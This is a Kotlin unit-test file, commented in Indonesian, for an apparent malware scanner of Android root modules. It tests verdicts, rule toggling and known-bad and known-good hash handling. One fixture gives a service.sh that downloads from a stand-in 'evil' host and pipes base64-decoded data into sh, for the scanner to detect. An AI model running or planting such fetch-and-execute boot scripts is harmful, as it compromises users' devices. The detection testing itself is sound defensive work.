package dev.tomoeisozaki.modguard.core.scanner

import dev.tomoeisozaki.modguard.core.model.ScanResult
import dev.tomoeisozaki.modguard.core.model.Verdict
import dev.tomoeisozaki.modguard.core.rules.RuleConfig
import dev.tomoeisozaki.modguard.core.rules.RuleRegistry
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test

class ModuleScannerTest {

    private val scanner = ModuleScanner()

    @Test
    fun `modul adblocker bersih menghasilkan CLEAN`() {
        val result = scanner.scan(ZipFixtures.cleanAdblocker())
        assertTrue(result is ScanResult.Success)
        result as ScanResult.Success
        assertEquals(Verdict.CLEAN, result.verdict)
        assertEquals(0, result.score)
    }

    @Test
    fun `modul downloader jahat menghasilkan DANGER`() {
        val result = scanner.scan(ZipFixtures.maliciousDownloader())
        assertTrue(result is ScanResult.Success)
        result as ScanResult.Success
        assertEquals(Verdict.DANGER, result.verdict)
        // Harus memuat temuan network + obfuscation, explainable dengan file & baris
        val ruleIds = result.findings.map { it.ruleId }.toSet()
        assertTrue("NET_FETCH_ON_BOOT" in ruleIds)
        assertTrue("OBFUSCATED_PAYLOAD" in ruleIds)
        assertTrue(result.findings.any { it.file != null && it.line != null })
    }

    @Test
    fun `zip rusak menghasilkan Error bukan crash`() {
        val result = scanner.scan(ZipFixtures.malformed())
        assertTrue(result is ScanResult.Error)
    }

    @Test
    fun `temuan diurutkan bobot tertinggi dulu`() {
        val result = scanner.scan(ZipFixtures.maliciousDownloader()) as ScanResult.Success
        val weights = result.findings.map { it.weight }
        assertEquals(weights.sortedDescending(), weights)
    }

    @Test
    fun `rule dapat dimatikan lewat registry`() {
        val disabled = RuleRegistry(
            config = mapOf("OBFUSCATED_PAYLOAD" to RuleConfig(enabled = false)),
        )
        val custom = ModuleScanner(registry = disabled)
        val result = custom.scan(ZipFixtures.maliciousDownloader()) as ScanResult.Success
        assertTrue(result.findings.none { it.ruleId == "OBFUSCATED_PAYLOAD" })
    }

    @Test
    fun `scan dari ScanContext (modul terpasang) menghasilkan verdict`() {
        // Simulasikan modul terpasang: script berbahaya dibaca lewat root, bukan zip.
        val context = dev.tomoeisozaki.modguard.core.rules.ScanContext(
            moduleInfo = dev.tomoeisozaki.modguard.core.model.ModuleInfo(
                "x", "X", "1", 1, author = "a", description = "d",
            ),
            inventory = dev.tomoeisozaki.modguard.core.model.ModuleInventory(
                scripts = mapOf("service.sh" to "wget http://evil/x\necho abc | base64 -d | sh\n"),
            ),
            zipSha256 = "fingerprint",
            hasModuleProp = true,
        )
        val result = scanner.scan(context)
        assertTrue(result.verdict != Verdict.CLEAN)
        assertTrue(result.findings.any { it.ruleId == "NET_FETCH_ON_BOOT" })
    }

    @Test
    fun `hash malware dari database membuat DANGER meski tanpa heuristik lain`() {
        // Verdict DANGER diandalkan pada database antivirus, bukan heuristik base64.
        val bad = "b".repeat(64)
        val context = dev.tomoeisozaki.modguard.core.rules.ScanContext(
            moduleInfo = dev.tomoeisozaki.modguard.core.model.ModuleInfo("x", "X", "1", 1, "a", "d"),
            inventory = dev.tomoeisozaki.modguard.core.model.ModuleInventory(
                files = listOf(dev.tomoeisozaki.modguard.core.model.ScannedFile("system/bin/x", 10, bad, true)),
            ),
            zipSha256 = "z",
            hasModuleProp = true,
        )
        val custom = ModuleScanner(knownBadHashes = setOf(bad))
        val result = custom.scan(context)
        assertEquals(Verdict.DANGER, result.verdict)
        assertTrue(result.findings.any { it.ruleId == "KNOWN_MALWARE_HASH" })
    }

    @Test
    fun `allowlist known-good menurunkan skor`() {
        // Hash zip bersih dimasukkan allowlist → tambahan finding pengurang (skor tetap 0 diklamp)
        val clean = ZipFixtures.cleanAdblocker()
        val sha = HashUtil.sha256(clean)
        val withAllow = ModuleScanner(knownGoodHashes = setOf(sha))
        val result = withAllow.scan(clean) as ScanResult.Success
        assertTrue(result.findings.any { it.ruleId == "KNOWN_GOOD" })
        assertEquals(Verdict.CLEAN, result.verdict)
    }
}
